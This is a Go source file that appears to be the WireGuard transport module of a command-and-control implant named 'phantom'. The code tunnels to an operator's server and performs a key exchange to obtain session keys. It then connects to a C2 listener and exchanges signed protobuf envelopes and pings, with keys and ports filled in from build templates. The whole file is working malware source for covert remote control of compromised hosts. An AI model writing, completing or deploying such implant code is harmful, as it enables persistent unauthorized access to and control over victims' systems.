//go:build windows || darwin || linux

package wireguard



import (
	"bufio"
	"bytes"
	"crypto/ed25519"
	"crypto/sha256"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"net"
	"net/netip"
	"strconv"
	"strings"
	"sync"
	"time"

	"log"

	"github.com/cryptdefender3232/phantom/implant/phantom/cryptography"
	pb "github.com/cryptdefender3232/phantom/protobuf/phantompb"

	"github.com/cryptdefender3232/phantom/implant/phantom/netstack"
	"golang.org/x/crypto/blake2b"
	"golang.zx2c4.com/wireguard/conn"
	"golang.zx2c4.com/wireguard/device"
	"golang.zx2c4.com/wireguard/tun"
	"google.golang.org/protobuf/proto"
)

var (
	YamuxPreface = "MUX/1"

	serverTunIP = "100.64.0.1"
	tunnelNet   *netstack.Net
	tunAddress  string

	wgImplantPrivKey  = `{{.Build.WGImplantPrivKey}}`
	wgServerPubKey    = `{{.Build.WGServerPubKey}}`
	wgPeerTunIP       = `{{.Config.WGPeerTunIP}}`
	wgKeyExchangePort = getWgKeyExchangePort()
	wgTcpCommsPort    = getWgTcpCommsPort()

	wgSessPrivKey string
	wgSessPubKey  string

	PingInterval = 2 * time.Minute
	failedConn   = 0
)

const wgEnvelopeSigningSeedPrefix = "env-signing-v1:"

var (
	envelopeSigningOnce  sync.Once
	envelopeSigningErr   error
	envelopeSigningKeyID uint64
	envelopeSigningPriv  ed25519.PrivateKey
)

func wgEnvelopeSigningKey() (ed25519.PrivateKey, uint64, error) {
	envelopeSigningOnce.Do(func() {
		peerKeyPair := cryptography.GetPeerAgeKeyPair()
		if peerKeyPair == nil || peerKeyPair.Private == "" || strings.Contains(peerKeyPair.Private, ".Build.PeerPrivateKey") {
			envelopeSigningErr = errors.New("[wireguard] missing peer private key")
			return
		}

		seed := sha256.Sum256([]byte(wgEnvelopeSigningSeedPrefix + peerKeyPair.Private))
		envelopeSigningPriv = ed25519.NewKeyFromSeed(seed[:])

		pub := envelopeSigningPriv.Public().(ed25519.PublicKey)
		digest := blake2b.Sum256(pub)
		envelopeSigningKeyID = binary.LittleEndian.Uint64(digest[:8])
	})

	return envelopeSigningPriv, envelopeSigningKeyID, envelopeSigningErr
}

func GetTNet() *netstack.Net {
	return tunnelNet
}

func GetTUNAddress() string {
	return tunAddress
}

func WriteEnvelope(connection net.Conn, envelope *pb.Envelope) error {
	data, err := proto.Marshal(envelope)
	if err != nil {
		log.Print("Envelope marshaling error: ", err)
		return err
	}

	signingKey, keyID, err := wgEnvelopeSigningKey()
	if err != nil {
		return err
	}
	rawSigBuf := make([]byte, cryptography.RawSigSize)
	binary.LittleEndian.PutUint16(rawSigBuf[:2], cryptography.EdDSA)
	binary.LittleEndian.PutUint64(rawSigBuf[2:10], keyID)
	copy(rawSigBuf[10:], ed25519.Sign(signingKey, data))
	if _, werr := connection.Write(rawSigBuf); werr != nil {
		log.Print("Socket error (write raw signature): ", werr)
		return werr
	}

	dataLengthBuf := new(bytes.Buffer)
	binary.Write(dataLengthBuf, binary.LittleEndian, uint32(len(data)))
	if _, werr := connection.Write(dataLengthBuf.Bytes()); werr != nil {
		log.Print("Socket error (write msg-length): ", werr)
		return werr
	}
	if _, werr := connection.Write(data); werr != nil {
		log.Print("Socket error (write msg): ", werr)
		return werr
	}
	return nil
}

func WritePing(connection net.Conn) error {
	log.Print("Socket ping")

	pingBuf, _ := proto.Marshal(&pb.Ping{Nonce: 31337})
	envelope := pb.Envelope{
		Type: pb.MsgPing,
		Data: pingBuf,
	}
	return WriteEnvelope(connection, &envelope)
}

func ReadEnvelope(connection net.Conn) (*pb.Envelope, error) {
	rawSigBuf := make([]byte, cryptography.RawSigSize)
	dataLengthBuf := make([]byte, 4)
	if len(rawSigBuf) == 0 || len(dataLengthBuf) == 0 || connection == nil {
		panic("[[GenerateCanary]]")
	}

	n, err := io.ReadFull(connection, rawSigBuf)
	if err != nil || n != len(rawSigBuf) {
		log.Printf("Socket error (read raw signature): %v\n", err)
		return nil, err
	}

	n, err = io.ReadFull(connection, dataLengthBuf)
	if err != nil || n != 4 {
		log.Printf("Socket error (read msg-length): %v\n", err)
		return nil, err
	}
	dataLength := int(binary.LittleEndian.Uint32(dataLengthBuf))

	if dataLength <= 0 {
		log.Printf("[pivot] read error: %s\n", err)
		return nil, errors.New("[wireguard] zero data length")
	}

	dataBuf := make([]byte, dataLength)

	n, err = io.ReadFull(connection, dataBuf)

	if err != nil || n != dataLength {
		log.Printf("Read error: %s\n", err)
		return nil, err
	}

	if !cryptography.MinisignVerifyRaw(dataBuf, rawSigBuf) {
		log.Printf("Invalid signature on wireguard envelope")
		return nil, errors.New("[wireguard] invalid signature")
	}

	envelope := &pb.Envelope{}
	err = proto.Unmarshal(dataBuf, envelope)
	if err != nil {
		log.Printf("Unmarshal envelope error: %v", err)
		return nil, err
	}

	return envelope, nil
}

func formatWGEndpoint(address string, port uint16) string {
	return net.JoinHostPort(address, strconv.Itoa(int(port)))
}

func getSessKeys(address string, port uint16) error {
	_, dev, tNet, err := bringUpWGInterface(address, port, wgImplantPrivKey, wgServerPubKey, wgPeerTunIP)
	if err != nil {
		return err
	}

	if err := dev.Up(); err != nil {
		return err
	}

	log.Printf("Initial wg connection. Attempting to connect to wg key exchange listener")

	keyExchangeConnection, err := tNet.Dial("tcp", fmt.Sprintf("%s:%d", serverTunIP, wgKeyExchangePort))
	if err != nil {
		log.Printf("Unable to connect to wg key exchange listener: %v", err)
		_ = dev.Down()
		return err
	}

	wgSessPrivKey, wgSessPubKey, tunAddress = doKeyExchange(keyExchangeConnection)

	log.Printf("Signaling wg device to go down")

	err = dev.Down()

	if err != nil {
		log.Printf("Failed to close device.Device: %s", err)
		return err
	}
	return nil
}

func WGConnect(address string, port uint16) (net.Conn, *device.Device, error) {
	if wgSessPrivKey == "" || failedConn > 2 {
		if err := getSessKeys(address, port); err != nil {
			failedConn++
			return nil, nil, err
		}
	}

	_, dev, tNet, err := bringUpWGInterface(address, port, wgSessPrivKey, wgSessPubKey, tunAddress)
	if err != nil {
		failedConn++
		return nil, nil, err
	}

	connection, err := tNet.Dial("tcp", fmt.Sprintf("%s:%d", serverTunIP, wgTcpCommsPort))
	if err != nil {
		log.Printf("Unable to connect to phantom listener: %v", err)
		failedConn++
		return nil, nil, err
	}

	log.Printf("Successfully connected to phantom listener")
	failedConn = 0
	tunnelNet = tNet
	return connection, dev, nil
}

func bringUpWGInterface(address string, port uint16, implantPrivKey string, serverPubKey string, netstackTunIP string) (tun.Device, *device.Device, *netstack.Net, error) {
	if netstackTunIP == "" {
		err := errors.New("[wireguard] Cannot connect to empty IP address")
		return nil, nil, nil, err
	}

	tun, tNet, err := netstack.CreateNetTUN(
		[]netip.Addr{netip.MustParseAddr(netstackTunIP)},
		[]netip.Addr{netip.MustParseAddr("127.0.0.1")},
		1420)
	if err != nil {
		log.Panic(err)
	}

	wgLogLevel := device.LogLevelSilent
	wgLogLevel = device.LogLevelVerbose

	dev := device.NewDevice(tun, conn.NewDefaultBind(), device.NewLogger(wgLogLevel, "[c2/wg] "))
	wgConf := bytes.NewBuffer(nil)
	fmt.Fprintf(wgConf, "private_key=%s\n", implantPrivKey)
	fmt.Fprintf(wgConf, "public_key=%s\n", serverPubKey)
	fmt.Fprintf(wgConf, "endpoint=%s\n", formatWGEndpoint(address, port))
	fmt.Fprintf(wgConf, "allowed_ip=%s/0\n", "0.0.0.0")

	log.Printf("Configuring wg device with: %s", wgConf.String())

	if err := dev.IpcSetOperation(bufio.NewReader(wgConf)); err != nil {
		log.Printf("Failed to set wg device config: %s", err)
		return nil, nil, nil, err
	}
	log.Printf("Successfully set wg device config")

	return tun, dev, tNet, nil
}

func doKeyExchange(conn net.Conn) (string, string, string) {
	log.Printf("Connected to key exchange listener")
	defer conn.Close()

	buff := make([]byte, 146)
	buffReader := bufio.NewReader(conn)

	_, err := io.ReadFull(buffReader, buff)
	if err != nil {
		log.Printf("Failed to read wg keys from key exchange listener: %s", err)
	}

	stringSlice := strings.Split(string(buff), "|")
	log.Printf("Retrieved new keys, priv:%s, pub:%s, ip:%s", stringSlice[0], stringSlice[1], net.IP(stringSlice[2]).String())
	return stringSlice[0], stringSlice[1], net.IP(stringSlice[2]).String()
}

func getWgKeyExchangePort() int {
	wgKeyExchangePort, err := strconv.Atoi(`{{.Config.WGKeyExchangePort}}`)
	if err != nil {
		return 1337
	}
	return wgKeyExchangePort
}

func getWgTcpCommsPort() int {
	wgTcpCommsPort, err := strconv.Atoi(`{{.Config.WGTcpCommsPort}}`)
	if err != nil {
		return 8888
	}
	return wgTcpCommsPort
}

